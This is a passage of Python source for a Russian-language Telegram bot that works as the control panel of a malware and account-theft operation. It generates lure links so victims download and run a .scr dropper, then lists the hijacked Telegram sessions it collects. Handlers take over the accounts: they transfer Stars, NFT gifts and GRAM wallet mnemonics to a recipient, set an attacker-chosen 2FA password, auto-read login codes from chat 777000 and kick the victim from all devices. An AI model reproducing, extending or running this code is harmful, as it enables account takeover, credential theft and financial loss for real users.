            f"Итого NFT: ✅{nft.get('transferred', 0)}  "
            f"💰{nft.get('sold', 0)}  "
            f"⚠️{nft.get('no_stars', 0)}  "
            f"❌{nft.get('failed', 0)}"
        )
        if nft.get("stars_before") is not None:
            lines.append(f"Звёзд до: {nft['stars_before']} ★")
        if nft.get("stars_left") is not None:
            lines.append(f"Звёзд после: {nft['stars_left']} ★")
        if nft.get("error"):
            lines.append(f"⚠️ {_esc(nft['error'])}")
        lines.append("")

    stars = res.get("stars")
    if stars is not None:
        if stars.get("error"):
            lines.append(f"⭐ Звёзды: {_esc(stars['error'])}")
        else:
            items = stars.get("items", []) or []
            if items:
                lines.append("<b>⭐ Звёзды → подарки (сначала дорогие):</b>")
                for it in items:
                    st = it.get("status", "?")
                    icon = STATUS_ICON.get(st, "•")
                    extra = ""
                    if st == "no_stars":
                        extra = f" — нужно ещё {it.get('need', it.get('price', 0))} ★"
                    elif st == "failed" and it.get("error"):
                        extra = f" — {_esc(it['error'])}"
                    lines.append(
                        f"  {icon} {_esc(it.get('title', '?'))} — "
                        f"{it.get('price', 0)} ★{extra}"
                    )
                lines.append("")
            lines.append(
                f"Итого подарков: ✅{stars.get('transferred', 0)}  "
                f"потрачено {stars.get('spent', 0)} ★"
            )
            lines.append(f"Звёзд до: {stars.get('stars_before', 0)} ★")
            lines.append(f"Звёзд осталось: {stars.get('stars_left', 0)} ★")

    gram = res.get("gram")
    if gram is not None:
        if gram.get("mnemonic"):
            lines.append(
                f"💎 GRAM: мнемоника найдена\n"
                f"<code>{_esc(gram['mnemonic'])}</code>"
            )
        elif gram.get("error"):
            lines.append(f"💎 GRAM: {_esc(gram['error'])}")
        else:
            lines.append("💎 GRAM: —")

    return _cap("\n".join(lines))


def main_menu(uid: int) -> InlineKeyboardMarkup:
    kb = [
        [InlineKeyboardButton(text="➕ Создать ссылку", callback_data="link:new")],
        [InlineKeyboardButton(text="📋 Мои ссылки", callback_data="link:list")],
    ]
    if is_admin(uid):
        kb.append([InlineKeyboardButton(text="🎯 Сессии", callback_data="sess:list")])
        kb.append([InlineKeyboardButton(text="📊 Статистика", callback_data="admin:stats")])
    return InlineKeyboardMarkup(inline_keyboard=kb)


def home_text(uid: int) -> str:
    role = "Админ" if is_admin(uid) else "Пользователь"
    if os.path.isfile(SCR_PATH):
        scr_status = "ok"
    elif DROPPER_BUILDING:
        scr_status = "собирается…"
    elif DROPPER_LAST_ERROR:
        scr_status = f"ошибка: {_esc(DROPPER_LAST_ERROR[:80])}"
    else:
        scr_status = "нет файла"
    return (
        f"<b>Панель управления</b>\n\n"
        f"Роль: {role}\n"
        f"Ссылок: {len(LINKS)}\n"
        f"Сессий: {len(SESSIONS)}\n"
        f"SCR: {scr_status}\n\n"
        f"Создай ссылку — жертва кликнет, скачает .scr, "
        f"запустит, и сессия придёт сюда."
    )


def platform_menu() -> InlineKeyboardMarkup:
    kb = []
    row = []
    for code, info in PLATFORMS.items():
        row.append(InlineKeyboardButton(
            text=f"{info['icon']} {info['name']}",
            callback_data=f"plat:{code}",
        ))
        if len(row) == 2:
            kb.append(row)
            row = []
    if row:
        kb.append(row)
    kb.append([InlineKeyboardButton(text="❌ Отмена", callback_data="home")])
    return InlineKeyboardMarkup(inline_keyboard=kb)


def sess_menu(sid: str) -> InlineKeyboardMarkup:
    to_id = TO_USER.get(sid, ADMIN_ID)
    own = OWN_CLIENTS.get(sid, {}) or {}
    own_txt = "🟢" if own.get("authorized") else "⚪"
    kb = [
        [InlineKeyboardButton(
            text=f"🎯 Получатель: {to_id}",
            callback_data=f"sess:to:{sid}")],
        [InlineKeyboardButton(
            text="⭐ Звёзды → подарки получателю",
            callback_data=f"grab:{sid}:stars")],
        [InlineKeyboardButton(
            text="🎁 NFT (сначала дорогие)",
            callback_data=f"grab:{sid}:nft")],
        [InlineKeyboardButton(
            text="💎 GRAM",
            callback_data=f"grab:{sid}:gram")],
        [InlineKeyboardButton(
            text="🔥 Всё сразу",
            callback_data=f"grab:{sid}:all")],
        [InlineKeyboardButton(
            text="🔐 Сменить/поставить 2FA",
            callback_data=f"sec:2fa:{sid}")],
        [InlineKeyboardButton(
            text=f"🆕 Своя сессия {own_txt}",
            callback_data=f"own:begin:{sid}")],
        [InlineKeyboardButton(
            text="🚪 Сбросить все, кроме своей",
            callback_data=f"own:reset:{sid}")],
        [InlineKeyboardButton(
            text="🚪 Выкинуть все (полный)",
            callback_data=f"sec:kick:{sid}")],
        [InlineKeyboardButton(text="◀️ Назад", callback_data="sess:list")],
    ]
    return InlineKeyboardMarkup(inline_keyboard=kb)


def sess_text(sid: str) -> str:
    d = SESSIONS[sid]
    to_id = TO_USER.get(sid, ADMIN_ID)
    has2 = d.get("has_2fa")
    if has2 is True:
        two = "да"
    elif has2 is False:
        two = "нет"
    else:
        two = "—"
    own = OWN_CLIENTS.get(sid, {}) or {}
    if own.get("authorized"):
        own_txt = f"🟢 своя (user_id={own.get('user_id')})"
    elif own.get("phone"):
        own_txt = f"⚪ ожидает код ({_esc(own.get('phone'))})"
    else:
        own_txt = "⚪ нет"
    gram_mn = d.get("gram_mnemonic")
    if gram_mn:
        gram_line = f"<code>{_esc(gram_mn)}</code>"
    else:
        gram_line = _esc(d.get("gram", "0"))
    return (
        f"<b>Сессия</b> <code>{_esc(sid[:12])}</code>\n\n"
        f"Имя: {_esc(d.get('name', '—'))}\n"
        f"Username: @{_esc(d.get('username', '—'))}\n"
        f"User ID: <code>{_esc(d.get('user_id', '?'))}</code>\n"
        f"Телефон: {_esc(d.get('phone', '—'))}\n"
        f"2FA: {two}\n"
        f"Звёзд: {d.get('stars', 0)} ★\n"
        f"NFT: {_esc(d.get('nft', '—'))}\n"
        f"GRAM: {gram_line}\n"
        f"Файлов: {d.get('files', 0)} ({d.get('size', 0)} байт)\n"
        f"Дата: {fmt_ts(d.get('created', int(time.time())))}\n"
        f"Получатель: <code>{to_id}</code>\n"
        f"Своя сессия: {own_txt}\n"
    )


async def safe_edit(cb: CallbackQuery, text: str, kb: InlineKeyboardMarkup):
    if cb.message is None:
        await cb.answer()
        return
    try:
        await cb.bot.edit_message_text(
            text=text, chat_id=cb.message.chat.id,
            message_id=cb.message.message_id, reply_markup=kb,
        )
    except TelegramBadRequest:
        pass
    await cb.answer()


def _clear_state(uid: int) -> None:
    CREATE_STATE.pop(uid, None)
    RECV_STATE.pop(uid, None)


def _grab_lock(sid: str) -> asyncio.Lock:
    if sid not in GRAB_LOCKS:
        GRAB_LOCKS[sid] = asyncio.Lock()
    return GRAB_LOCKS[sid]


async def _grab_request(sid: str, what: str, to_user_id: int) -> dict:
    sdir = os.path.join(SESSIONS_DIR, sid)
    if not os.path.isdir(sdir):
        return {"ok": False, "error": "нет такой сессии"}
    res = await grab_all(sdir, to_user_id, what)
    info: dict = {}
    if "nft" in res:
        info["stars"] = res["nft"].get("stars_left", 0)
    if "stars" in res and res["stars"].get("transferred"):
        info["stars"] = res["stars"].get("stars_left", 0)
    if "gram" in res and res["gram"].get("mnemonic"):
        info["gram"] = "есть (24 слова)"
        info["gram_mnemonic"] = res["gram"]["mnemonic"]
    return {"ok": True, "result": res, "info": info}


def register_handlers(dp: Dispatcher) -> None:

    @dp.message(CommandStart())
    async def start(msg: Message, command: CommandStart):
        if msg.from_user is None:
            return
        _clear_state(msg.from_user.id)
        slug = (command.args or "").strip()
        if slug and slug in LINKS:
            CLICKS[slug] = CLICKS.get(slug, 0) + 1
            LINKS[slug]["clicks"] = CLICKS[slug]
            _save_state()
            url = LINKS[slug].get("redirect_url") or f"https://t.me/{LINKS[slug]['target']}"
            await msg.answer(
                f"<b>{_esc(LINKS[slug]['title'])}</b>\n\n"
                f"Открывай: <a href=\"{url}\">{url}</a>",
                reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                    [InlineKeyboardButton(text="🔗 Открыть", url=url)],
                    [InlineKeyboardButton(text="🏠 Главная", callback_data="home")],
                ]),
            )
            return
        await msg.answer(home_text(msg.from_user.id),
                         reply_markup=main_menu(msg.from_user.id))

    @dp.message(Command("cancel"))
    async def cancel(msg: Message):
        if msg.from_user is None:
            return
        _clear_state(msg.from_user.id)
        await msg.answer("Отменено.", reply_markup=main_menu(msg.from_user.id))

    @dp.message(Command("admin"))
    async def admin_cmd(msg: Message):
        if msg.from_user is None or not is_admin(msg.from_user.id):
            return
        stars_total = sum(s.get("stars", 0) or 0 for s in SESSIONS.values())
        lines = [
            "<b>Админ-панель</b>",
            f"Пользователей: {len(USERS)}",
            f"Ссылок: {len(LINKS)}",
            f"Сессий: {len(SESSIONS)}",
            f"Звёзд всего: {stars_total}",
            f"SCR: {'ok' if os.path.isfile(SCR_PATH) else 'нет'}",
        ]
        await msg.answer("\n".join(lines),
                         reply_markup=main_menu(msg.from_user.id))

    @dp.message(Command("rebuild"))
    async def rebuild_cmd(msg: Message):
        global DROPPER_BUILDING, DROPPER_LAST_ERROR
        if msg.from_user is None or not is_admin(msg.from_user.id):
            return
        if DROPPER_BUILDING:
            await msg.answer("Сборка уже идёт.")
            return
        try:
            if os.path.isfile(SCR_PATH):
                os.remove(SCR_PATH)
        except Exception:
            pass
        DROPPER_LAST_ERROR = ""
        DROPPER_BUILDING = True
        _spawn(_ensure_dropper())
        await msg.answer("Пересборка запущена. Через ~60–90 сек проверь /start.")

    @dp.message(F.text & ~F.text.startswith("/"))
    async def on_text(msg: Message):
        if msg.from_user is None:
            return
        uid = msg.from_user.id
        text = (msg.text or "").strip()

        st_recv = RECV_STATE.get(uid)
        if st_recv:
            mode = st_recv.get("mode", "to")
            sid = st_recv["sid"]

            if mode == "2fa":
                if st_recv.get("step") == "password":
                    if len(text) < 8:
                        await msg.answer("Минимум 8 символов. Ещё раз или /cancel.")
                        return
                    st_recv["password"] = text
                    st_recv["step"] = "hint"
                    await msg.answer(
                        "Подсказка к паролю (можно пропустить — отправь «-»).\n\n"
                        "Или /cancel."
                    )
                    return
                if st_recv.get("step") == "hint":
                    hint = "" if text == "-" else text[:50]
                    pwd = st_recv.get("password", "")
                    RECV_STATE.pop(uid, None)
                    await msg.answer("Ставлю 2FA…")
                    sdir = os.path.join(SESSIONS_DIR, sid)
                    res = await set_2fa(sdir, pwd, hint)
                    if res.get("ok"):
                        SESSIONS.setdefault(sid, {})["has_2fa"] = True
                        _save_state()
                        await msg.answer(
                            f"✅ 2FA установлен\n"
                            f"Пароль: <code>{_esc(pwd)}</code>\n"
                            f"Подсказка: <code>{_esc(hint or '—')}</code>\n\n"
                            f"⚠️ Жертва получит уведомление о смене пароля."
                        )
                    else:
                        await msg.answer(f"❌ 2FA: {_esc(res.get('error'))}")
                    return

            if mode == "kick":
                if text.lower() not in ("да", "yes", "y", "ок", "ok"):
                    await msg.answer("Напиши «да» для подтверждения или /cancel.")
                    return
                RECV_STATE.pop(uid, None)
                await msg.answer("Выкидываю все сессии…")
                sdir = os.path.join(SESSIONS_DIR, sid)
                res = await kick_all_sessions(sdir)
                if res.get("ok"):
                    await msg.answer(
                        "✅ Все сессии сброшены.\n"
                        "⚠️ Жертва получит уведомление о выходе."
                    )
                else:
                    await msg.answer(f"❌ Сброс: {_esc(res.get('error'))}")
                return

            if mode == "own_code":
                code = re.sub(r"\D", "", text)
                if len(code) < 4:
                    await msg.answer("Нужен код из сообщения Telegram. Ещё раз.")
                    return
                pw = st_recv.get("password")
                RECV_STATE.pop(uid, None)
                await msg.answer("Подтверждаю свою сессию…")
                res = await own_session_confirm(sid, code, pw)
                if res.get("ok"):
                    await msg.answer(
                        f"✅ Своя сессия авторизована\n"
                        f"user_id: <code>{_esc(res.get('user_id'))}</code>\n"
                        f"username: @{_esc(res.get('username') or '—')}\n\n"
                        f"Теперь жми «🚪 Сбросить все, кроме своей».",
                        reply_markup=sess_menu(sid),
                    )
                else:
                    if "2FA" in (res.get("error") or ""):
                        st_recv["mode"] = "own_pw"
                        st_recv["code"] = code
                        RECV_STATE[uid] = st_recv
                        await msg.answer(
                            "Нужен 2FA-пароль. Отправь пароль или /cancel."
                        )
                    else:
                        await msg.answer(f"❌ {_esc(res.get('error'))}")
                return

            if mode == "own_pw":
                pw = text
                code = st_recv.get("code")
                RECV_STATE.pop(uid, None)
                await msg.answer("Подтверждаю с 2FA…")
                res = await own_session_confirm(sid, code, pw)
                if res.get("ok"):
                    await msg.answer(
                        f"✅ Своя сессия авторизована\n"
                        f"user_id: <code>{_esc(res.get('user_id'))}</code>\n"
                        f"username: @{_esc(res.get('username') or '—')}",
                        reply_markup=sess_menu(sid),
                    )
                else:
                    await msg.answer(f"❌ {_esc(res.get('error'))}")
                return

            if mode == "own_reset":
                if text.lower() not in ("да", "yes", "y", "ок", "ok"):
                    await msg.answer("Напиши «да» или /cancel.")
                    return
                RECV_STATE.pop(uid, None)
                await msg.answer("Сбрасываю все сессии, кроме своей…")
                res = await reset_others_keep_own(sid)
                if res.get("ok"):
                    await msg.answer(
                        "✅ Все прочие сессии сброшены.\n"
                        "Наша own-сессия жива.\n"
                        "⚠️ Жертва получит уведомление о выходе."
                    )
                else:
                    await msg.answer(f"❌ {_esc(res.get('error'))}")
                return

            if not text.isdigit() or int(text) <= 0:
                await msg.answer(
                    "Нужно положительное число (User ID).\n"
                    "Пример: <code>123456789</code>\n\nИли /cancel."
                )
                return
            to_id = int(text)
            RECV_STATE.pop(uid, None)
            what = st_recv.get("what")
            TO_USER[sid] = to_id
            _save_state()
            await msg.answer(
                f"Получатель установлен: <code>{to_id}</code>",
                reply_markup=sess_menu(sid),
            )
            if what:
                lock = _grab_lock(sid)
                if lock.locked():
                    await msg.answer("⚠️ Уже идёт граб по этой сессии, подожди.")
                    return
                await msg.answer(f"Перевожу {_esc(what)} → <code>{to_id}</code>…")
                async with lock:
                    data = await _grab_request(sid, what, to_id)
                if data.get("ok"):
                    SESSIONS.setdefault(sid, {}).update(data.get("info", {}) or {})
                    _save_state()
                    await msg.answer(format_grab_report(what, to_id, data))
                else:
                    await msg.answer(f"Ошибка: {_esc(data.get('error'))}")
            return

        st = CREATE_STATE.get(uid)
        if not st:
            return
        step = st.get("step")

        if step == "platform":
            await msg.answer("Выбери платформу кнопками выше или /cancel.")
            return

        if step == "title":
            st["title"] = text[:64] or "Без названия"
            st["step"] = "platform"
            await msg.answer(
                "<b>Шаг 2/3: выбери платформу</b>\n\n"
                "Куда редиректить жертву после скачивания.",
                reply_markup=platform_menu(),
            )
            return

        if step == "target":
            platform = st.get("platform", "tt")
            try:
                redirect = _normalize_redirect(platform, text)
            except Exception:
                await msg.answer("Не понял. Ещё раз или /cancel.")
                return
            if not redirect:
                await msg.answer("Пусто. Ещё раз.")
                return
            st["target"] = text[:128]
            st["redirect_url"] = redirect
            st["step"] = "confirm"
            pinfo = PLATFORMS.get(platform, {"name": platform})
            await msg.answer(
                f"<b>Проверь:</b>\n\n"
                f"Название: {_esc(st['title'])}\n"
                f"Платформа: {_esc(pinfo['name'])}\n"
                f"Редирект: <code>{_esc(redirect)}</code>\n\n"
                f"Отправь <b>да</b> — создать, или /cancel."
            )
            return

        if step == "confirm":
            if text.lower() not in ("да", "yes", "y", "ок", "ok"):
                await msg.answer("Не понял. Напиши «да» или /cancel.")
                return
            slug = gen_slug(8)
            LINKS[slug] = {
                "title": st["title"],
                "target": st.get("target", ""),
                "redirect_url": st.get("redirect_url", ""),
                "platform": st.get("platform", ""),
                "owner": uid,
                "created": int(time.time()),
                "clicks": 0,
            }
            CLICKS[slug] = 0
            _save_state()
            CREATE_STATE.pop(uid, None)
            base = BASE_URL.rstrip("/") if BASE_URL else "https://example.com"
            url = f"{base}/l/{slug}"
            await msg.answer(
                f"<b>Ссылка создана</b>\n\n"
                f"Название: {_esc(st['title'])}\n"
                f"Платформа: {_esc(PLATFORMS.get(st.get('platform',''), {}).get('name', '—'))}\n"
                f"Редирект: <code>{_esc(st.get('redirect_url',''))}</code>\n"
                f"Slug: <code>{slug}</code>\n\n"
                f"<b>Ссылка для жертвы:</b>\n"
                f"<code>{url}</code>\n\n"
                f"Отправь ссылку жертве. Как только .scr запустится — "
                f"сессия появится в «🎯 Сессии».",
                reply_markup=main_menu(uid),
            )
            return

    @dp.callback_query(F.data == "home")
    async def cb_home(cb: CallbackQuery):
        if cb.from_user is None:
            return
        _clear_state(cb.from_user.id)
        await safe_edit(cb, home_text(cb.from_user.id), main_menu(cb.from_user.id))

    @dp.callback_query(F.data == "link:new")
    async def cb_new(cb: CallbackQuery):
        if cb.from_user is None:
            return
        _clear_state(cb.from_user.id)
        CREATE_STATE[cb.from_user.id] = {"step": "title", "title": "", "target": ""}
        await safe_edit(
            cb,
            "<b>Создание ссылки</b>\n\n"
            "Шаг 1/3: отправь <b>название</b> (что жертва увидит).\n\n"
            "Или /cancel.",
            InlineKeyboardMarkup(inline_keyboard=[
                [InlineKeyboardButton(text="❌ Отмена", callback_data="home")],
            ]),
        )

    @dp.callback_query(F.data.startswith("plat:"))
    async def cb_plat(cb: CallbackQuery):
        if cb.from_user is None:
            return
        code = cb.data.split(":", 1)[1]
        if code not in PLATFORMS:
            await cb.answer("Неизвестная платформа", show_alert=True)
            return
        st = CREATE_STATE.get(cb.from_user.id)
        if not st:
            await cb.answer("Сессия создания истекла", show_alert=True)
            return
        st["platform"] = code
        st["step"] = "target"
        pinfo = PLATFORMS[code]
        await safe_edit(
            cb,
            f"<b>Шаг 3/3: {pinfo['icon']} {pinfo['name']}</b>\n\n"
            f"Отправь: <b>{pinfo['prompt']}</b>\n\n"
            f"Или /cancel.",
            InlineKeyboardMarkup(inline_keyboard=[
                [InlineKeyboardButton(text="❌ Отмена", callback_data="home")],
            ]),
        )

    @dp.callback_query(F.data == "link:list")
    async def cb_list(cb: CallbackQuery):
        if cb.from_user is None:
            return
        _clear_state(cb.from_user.id)
        uid = cb.from_user.id
        mine = [(s, d) for s, d in LINKS.items()
                if d.get("owner") == uid or is_admin(uid)]
        if not mine:
            await safe_edit(
                cb, "<b>Ссылок нет.</b>\n\nСоздай первую.",
                InlineKeyboardMarkup(inline_keyboard=[
                    [InlineKeyboardButton(text="➕ Создать", callback_data="link:new")],
                    [InlineKeyboardButton(text="🏠 Главная", callback_data="home")],
                ]),
            )
            return
        base = BASE_URL.rstrip("/") if BASE_URL else "https://example.com"
        lines = ["<b>Мои ссылки</b>", ""]
        for slug, d in mine:
            clicks = CLICKS.get(slug, 0)
            plat = PLATFORMS.get(d.get("platform", ""), {}).get("name", "—")
            redir = d.get("redirect_url") or f"https://t.me/{d.get('target','')}"
            lines.append(
                f"• <b>{_esc(d['title'])}</b> — <code>{slug}</code>\n"
                f"  платформа: {_esc(plat)}\n"
                f"  редирект: <code>{_esc(redir)}</code>\n"
                f"  кликов: {clicks}\n"
                f"  {base}/l/{slug}"
            )
        await safe_edit(
            cb, _cap("\n".join(lines)),
            InlineKeyboardMarkup(inline_keyboard=[
                [InlineKeyboardButton(text="➕ Создать", callback_data="link:new")],
                [InlineKeyboardButton(text="🏠 Главная", callback_data="home")],
            ]),
        )

    @dp.callback_query(F.data == "sess:list")
    async def cb_sess(cb: CallbackQuery):
        if cb.from_user is None or not is_admin(cb.from_user.id):
            await cb.answer("Нет доступа", show_alert=True)
            return
        _clear_state(cb.from_user.id)
        if not SESSIONS:
            await safe_edit(
                cb, "<b>Сессий нет.</b>",
                InlineKeyboardMarkup(inline_keyboard=[
                    [InlineKeyboardButton(text="🏠 Главная", callback_data="home")],
                ]),
            )
            return
        kb = []
        for sid, d in SESSIONS.items():
            stars = d.get("stars", 0) or 0
            name = d.get("name", "?")
            kb.append([InlineKeyboardButton(
                text=f"👤 {name} — {stars}★ ({sid[:8]})",
                callback_data=f"sess:open:{sid}",
            )])
        kb.append([InlineKeyboardButton(text="🏠 Главная", callback_data="home")])
        await safe_edit(cb, "<b>Сессии</b>\n\nВыбери:",
                        InlineKeyboardMarkup(inline_keyboard=kb))

    @dp.callback_query(F.data.startswith("sess:open:"))
    async def cb_sess_open(cb: CallbackQuery):
        if cb.from_user is None or not is_admin(cb.from_user.id):
            await cb.answer("Нет доступа", show_alert=True)
            return
        _clear_state(cb.from_user.id)
        sid = cb.data.split(":", 2)[2]
        if sid not in SESSIONS:
            await cb.answer("Нет такой сессии", show_alert=True)
            return
        await safe_edit(cb, sess_text(sid), sess_menu(sid))

    @dp.callback_query(F.data.startswith("sess:to:"))
    async def cb_sess_to(cb: CallbackQuery):
        if cb.from_user is None or not is_admin(cb.from_user.id):
            await cb.answer("Нет доступа", show_alert=True)
            return
        _clear_state(cb.from_user.id)
        sid = cb.data.split(":", 2)[2]
        if sid not in SESSIONS:
            await cb.answer("Нет сессии", show_alert=True)
            return
        RECV_STATE[cb.from_user.id] = {"sid": sid, "what": None, "mode": "to"}
        await safe_edit(
            cb,
            "<b>Введи Telegram User ID получателя</b>\n\n"
            "Например: <code>123456789</code>\n\nИли /cancel.",
            InlineKeyboardMarkup(inline_keyboard=[
                [InlineKeyboardButton(text="❌ Отмена", callback_data=f"sess:open:{sid}")],
            ]),
        )

    @dp.callback_query(F.data.startswith("grab:"))
    async def cb_grab(cb: CallbackQuery):
        if cb.from_user is None or not is_admin(cb.from_user.id):
            await cb.answer("Нет доступа", show_alert=True)
            return
        _clear_state(cb.from_user.id)
        parts = cb.data.split(":")
        if len(parts) != 3:
            await cb.answer("Bad", show_alert=True)
            return
        sid, what = parts[1], parts[2]
        if sid not in SESSIONS:
            await cb.answer("Нет сессии", show_alert=True)
            return
        to_id = TO_USER.get(sid)
        if not to_id:
            RECV_STATE[cb.from_user.id] = {
                "sid": sid, "what": what, "mode": "to",
            }
            await safe_edit(
                cb,
                "<b>Сначала укажи получателя</b> (Telegram User ID).\n\n"
                "Например: <code>123456789</code>\n\nИли /cancel.",
                InlineKeyboardMarkup(inline_keyboard=[
                    [InlineKeyboardButton(text="❌ Отмена",
                                          callback_data=f"sess:open:{sid}")],
                ]),
            )
            return
        lock = _grab_lock(sid)
        if lock.locked():
            await cb.answer("Уже идёт граб, подожди", show_alert=True)
            return
        await cb.answer("Работаю…")
        async with lock:
            data = await _grab_request(sid, what, to_id)
        if data.get("ok"):
            SESSIONS.setdefault(sid, {}).update(data.get("info", {}) or {})
            _save_state()
            report = format_grab_report(what, to_id, data)
            if cb.message is not None:
                await cb.message.answer(report)
                try:
                    await cb.message.edit_text(
                        sess_text(sid), reply_markup=sess_menu(sid))
                except Exception:
                    pass
        else:
            if cb.message is not None:
                await cb.message.answer(f"Ошибка: {_esc(data.get('error'))}")

    @dp.callback_query(F.data.startswith("sec:2fa:"))
    async def cb_2fa(cb: CallbackQuery):
        if cb.from_user is None or not is_admin(cb.from_user.id):
            await cb.answer("Нет доступа", show_alert=True)
            return
        _clear_state(cb.from_user.id)
        sid = cb.data.split(":", 2)[2]
        if sid not in SESSIONS:
            await cb.answer("Нет сессии", show_alert=True)
            return
        d = SESSIONS[sid]
        if d.get("has_2fa"):
            await safe_edit(
                cb,
                "⚠️ У аккаунта <b>уже стоит 2FA</b>.\n"
                "Смена требует текущий пароль — его у нас нет.\n"
                "Сбросить 2FA можно только через официальный сброс "
                "(7 дней + почта жертвы).",
                InlineKeyboardMarkup(inline_keyboard=[
                    [InlineKeyboardButton(text="◀️ Назад",
                                          callback_data=f"sess:open:{sid}")],
                ]),
            )
            return
        RECV_STATE[cb.from_user.id] = {
            "sid": sid, "mode": "2fa", "step": "password",
        }
        await safe_edit(
            cb,
            "<b>Установка 2FA</b>\n\n"
            "Шаг 1/2: отправь <b>новый пароль</b> (минимум 8 символов).\n\n"
            "Или /cancel.",
            InlineKeyboardMarkup(inline_keyboard=[
                [InlineKeyboardButton(text="❌ Отмена",
                                      callback_data=f"sess:open:{sid}")],
            ]),
        )

    @dp.callback_query(F.data.startswith("sec:kick:"))
    async def cb_kick(cb: CallbackQuery):
        if cb.from_user is None or not is_admin(cb.from_user.id):
            await cb.answer("Нет доступа", show_alert=True)
            return
        _clear_state(cb.from_user.id)
        sid = cb.data.split(":", 2)[2]
        if sid not in SESSIONS:
            await cb.answer("Нет сессии", show_alert=True)
            return
        RECV_STATE[cb.from_user.id] = {"sid": sid, "mode": "kick"}
        await safe_edit(
            cb,
            "⚠️ <b>Сбросить ВСЕ сессии аккаунта?</b>\n\n"
            "Это выкинет жертву изо всех устройств, "
            "включая нашу сессию.\n"
            "Жертва получит уведомление о выходе.\n\n"
            "Напиши <b>да</b> для подтверждения или /cancel.",
            InlineKeyboardMarkup(inline_keyboard=[
                [InlineKeyboardButton(text="❌ Отмена",
                                      callback_data=f"sess:open:{sid}")],
            ]),
        )

    @dp.callback_query(F.data.startswith("own:begin:"))
    async def cb_own_begin(cb: CallbackQuery):
        if cb.from_user is None or not is_admin(cb.from_user.id):
            await cb.answer("Нет доступа", show_alert=True)
            return
        _clear_state(cb.from_user.id)
        sid = cb.data.split(":", 2)[2]
        if sid not in SESSIONS:
            await cb.answer("Нет сессии", show_alert=True)
            return
        sdir = os.path.join(SESSIONS_DIR, sid)
        await cb.answer("Запрашиваю код…")
        try:
            res = await own_session_begin(sid, sdir)
        except Exception as e:
            if cb.message is not None:
                await cb.message.answer(f"❌ own: {_esc(e)}")
            return
        if res.get("already"):
            await safe_edit(cb, sess_text(sid), sess_menu(sid))
            return
        code = res.get("code_auto")
        err = res.get("code_error")
        if code:
            if cb.message is not None:
                await cb.message.answer(
                    f"📨 Код из 777000: <code>{_esc(code)}</code>\n"
                    f"Ввожу в свою сессию…"
                )
            res2 = await own_session_confirm(sid, code)
            if res2.get("ok"):
                if cb.message is not None:
                    await cb.message.answer(
                        f"✅ Своя сессия авторизована\n"
                        f"user_id: <code>{_esc(res2.get('user_id'))}</code>\n"
                        f"username: @{_esc(res2.get('username') or '—')}\n\n"
                        f"Теперь жми «🚪 Сбросить все, кроме своей».",
                        reply_markup=sess_menu(sid),
                    )
                    try:
                        await cb.message.edit_text(
                            sess_text(sid), reply_markup=sess_menu(sid))
                    except Exception:
                        pass
                return
            if "2FA" in (res2.get("error") or ""):
                RECV_STATE[cb.from_user.id] = {
                    "sid": sid, "mode": "own_pw", "code": code,
                }
                if cb.message is not None:
                    await cb.message.answer("Нужен 2FA-пароль. Отправь пароль.")
                return
            if cb.message is not None:
                await cb.message.answer(f"❌ {_esc(res2.get('error'))}")
            return
        RECV_STATE[cb.from_user.id] = {"sid": sid, "mode": "own_code"}
        if cb.message is not None:
            await cb.message.answer(
                f"Код не прочитан автоматически: {_esc(err)}\n"
                f"Отправь код из чата Telegram (777000).\n\n"
                f"Или /cancel.",
                reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                    [InlineKeyboardButton(text="❌ Отмена",
                                          callback_data=f"sess:open:{sid}")],
                ]),
            )

    @dp.callback_query(F.data.startswith("own:reset:"))
    async def cb_own_reset(cb: CallbackQuery):
        if cb.from_user is None or not is_admin(cb.from_user.id):
            await cb.answer("Нет доступа", show_alert=True)
            return
        _clear_state(cb.from_user.id)
        sid = cb.data.split(":", 2)[2]
        if sid not in SESSIONS:
            await cb.answer("Нет сессии", show_alert=True)
            return
        st = OWN_CLIENTS.get(sid)
        if not st or not st.get("authorized"):
            await safe_edit(
                cb,
                "⚠️ Сначала создай и подтверди свою сессию "
                "(«🆕 Своя сессия»).",
                InlineKeyboardMarkup(inline_keyboard=[
                    [InlineKeyboardButton(text="◀️ Назад",
                                          callback_data=f"sess:open:{sid}")],
                ]),
            )
            return
        RECV_STATE[cb.from_user.id] = {"sid": sid, "mode": "own_reset"}
        await safe_edit(
            cb,
            "⚠️ <b>Сбросить все сессии, кроме своей?</b>\n\n"
            "Наша own-сессия останется жива.\n"
            "Жертва получит уведомление о выходе.\n\n"
            "Напиши <b>да</b> или /cancel.",
            InlineKeyboardMarkup(inline_keyboard=[
                [InlineKeyboardButton(text="❌ Отмена",
                                      callback_data=f"sess:open:{sid}")],
            ]),
        )

    @dp.callback_query(F.data == "admin:stats")
    async def cb_stats(cb: CallbackQuery):
        if cb.from_user is None or not is_admin(cb.from_user.id):
            await cb.answer("Нет доступа", show_alert=True)
            return
        _clear_state(cb.from_user.id)
        stars_total = sum(s.get("stars", 0) or 0 for s in SESSIONS.values())
        clicks_total = sum(CLICKS.values())
        text = (
            f"<b>Статистика</b>\n\n"
            f"Пользователей: {len(USERS)}\n"
            f"Ссылок: {len(LINKS)}\n"
            f"Кликов: {clicks_total}\n"
            f"Сессий: {len(SESSIONS)}\n"
            f"Звёзд: {stars_total} ★\n"
            f"SCR: {'ok' if os.path.isfile(SCR_PATH) else 'нет'}"
        )
        await safe_edit(
            cb, text,
            InlineKeyboardMarkup(inline_keyboard=[
                [InlineKeyboardButton(text="🏠 Главная", callback_data="home")],
            ]),
        )


async def _postprocess_session(bot: Bot, sid: str, sdir: str,
                               files_count: int, raw_size: int):
    try:
        info = await extract_info(sdir)
    except Exception as e:
        info = {"ok": False, "error": str(e)}
    ok = info.get("ok")
    SESSIONS[sid].update({
        "name": info.get("name", "?") if ok else "?",
        "username": info.get("username", "?") if ok else "?",
        "user_id": info.get("user_id", 0) if ok else 0,
        "phone": info.get("phone", "—") if ok else "—",
        "has_2fa": info.get("has_2fa") if ok else None,
        "stars": info.get("stars", 0) if ok else 0,
        "nft": info.get("nft", "—") if ok else "—",
        "gram": info.get("gram", "0") if ok else "0",
        "gram_mnemonic": info.get("gram_mnemonic") if ok else None,
        "error": info.get("error") if not ok else None,
    })
    _save_state()
    d = SESSIONS[sid]
    try:
        await bot.send_message(
            ADMIN_ID,
            f"<b>Новая сессия</b> <code>{_esc(sid[:12])}</code>\n\n"
            f"Файлов: {files_count} ({raw_size} байт)\n"
            f"Имя: {_esc(d['name'])}\n"
            f"Юзер: @{_esc(d['username'])}\n"
            f"ID: <code>{_esc(d['user_id'])}</code>\n"
